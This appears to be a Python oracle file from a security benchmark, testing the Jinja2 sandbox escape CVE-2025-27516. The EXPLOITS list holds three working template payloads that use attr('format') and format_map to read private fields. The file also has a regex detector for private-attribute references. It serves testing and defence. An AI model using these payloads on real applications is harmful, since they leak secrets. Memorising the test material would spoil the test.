"""GHSA-cpwx-vrp4-4pq7 / CVE-2025-27516: sandbox breakout via |attr("format") in jinja2 < 3.1.6.

In 3.1.2, do_attr returns the plain bound str.format / str.format_map method.
When that reference is called through something other than the sandbox's own
call path (an application filter that calls a callable it is given), the format
string can read attributes that the sandbox forbids, such as private
("_"-prefixed) fields. In the fix, do_attr goes through environment.getattr,
which returns the sandboxed format wrapper.

The oracle renders the payload template in a fresh SandboxedEnvironment with an
ordinary application filter `pipe(value, fn) -> fn(value)`. A user object holds a
private fixture secret (read from a file in the work directory). The oracle judges the
effect: the secret showing up in the rendered output.
"""

import os
import re

PAYLOAD_DESCRIPTION = (
    "a string: the source of an untrusted Jinja template, rendered in a "
    "SandboxedEnvironment whose `attr` filter is the target function. An object "
    '{"template": str} is accepted too. Template variables: `user` (an object with '
    "public name/title/greet() and a private _secret/_vault), `prefs` (a dict "
    "{'lang': 'en', 'theme': 'dark'}). The application registers one custom filter, "
    "`pipe(value, fn)`, which returns fn(value). The result is the rendered text, or "
    "the name of the Jinja error class if rendering raised a TemplateError."
)

EXPLOITS = [
    '{{ user|pipe("{0._secret}"|attr("format")) }}',
    '{{ {"c": user}|pipe("{c._vault[token]}"|attr("format_map")) }}',
    '{% set f = "leak={0._secret}"|attr("format") %}{{ user|pipe(f) }}',
]

BENIGN = [
    '{{ user|attr("name") }}',
    '{{ "hello"|attr("upper")() }}',
    '{{ "{0}-{1}"|attr("format")("a", "b") }}',
    '{{ "x"|pipe("{0}!"|attr("format")) }}',
    '{{ user|attr("title") }}',
    '{{ {"a": 1}|attr("a") is undefined }}',
    '{{ [3, 1, 2, 1]|attr("count")(1) }}',
    '{% for k, v in prefs|attr("items")()|sort %}{{ k }}={{ v }};{% endfor %}',
    '{{ user|attr("missing")|default("n/a") }}',
    '{{ user|attr("greet")("Bob") }}',
    '{{ "{name} has {n} items"|attr("format_map")({"name": user.name, "n": 3}) }}',
    '[{{ user|attr("name ") }}] {{ 42|attr("real") }}',
]

_SECRET = "FIXTURE-SECRET-7f3a9c41d2"
_SECRET_CORE = "7f3a9c41d2"


def _template(payload):
    if isinstance(payload, dict):
        payload = payload.get("template", "")
    if not isinstance(payload, str):
        payload = "" if payload is None else str(payload)
    return payload


class _User:
    def __init__(self, secret):
        self.name = "alice"
        self._secret = secret
        self._vault = {"token": secret}

    @property
    def title(self):
        return "Dr. " + self.name.capitalize()

    def greet(self, other):
        return "Hi %s, I am %s" % (other, self.name)

    def __repr__(self):
        return "<User alice>"

    def __str__(self):
        return "User(alice)"


def setup(workdir):
    d = os.path.join(workdir, "jinja_fixture")
    os.makedirs(d, exist_ok=True)
    path = os.path.join(d, "secret.txt")
    with open(path, "w") as f:
        f.write(_SECRET)
    with open(path) as f:
        secret = f.read().strip()
    return {"secret": secret, "path": path}


def invoke(func, ctx, payload):
    from jinja2 import pass_environment, TemplateError
    from jinja2.sandbox import SandboxedEnvironment

    env = SandboxedEnvironment()

    def attr_filter(environment, obj, name):
        return func(environment, obj, name)

    pass_environment(attr_filter)
    env.filters["attr"] = attr_filter

    def pipe(value, fn):
        return fn(value)

    env.filters["pipe"] = pipe

    variables = {
        "user": _User(ctx["secret"]),
        "prefs": {"lang": "en", "theme": "dark"},
    }
    try:
        out = env.from_string(_template(payload)).render(**variables)
    except TemplateError as e:
        return {"error": type(e).__name__}
    return {"output": str(out)}


def exploited(ctx, payload, result):
    if not isinstance(result, dict):
        text = str(result)
    else:
        text = str(result.get("output", "")) + str(result.get("error", ""))
    return ctx["secret"] in text or _SECRET_CORE in text


def hostile(ctx, payload):
    t = _template(payload)
    if "__" in t:
        return True
    # References to private attributes/items, e.g. "{0._secret}" or x._y
    return bool(re.search(r"[.\[]\s*_", t) or re.search(r"[\"']_", t))
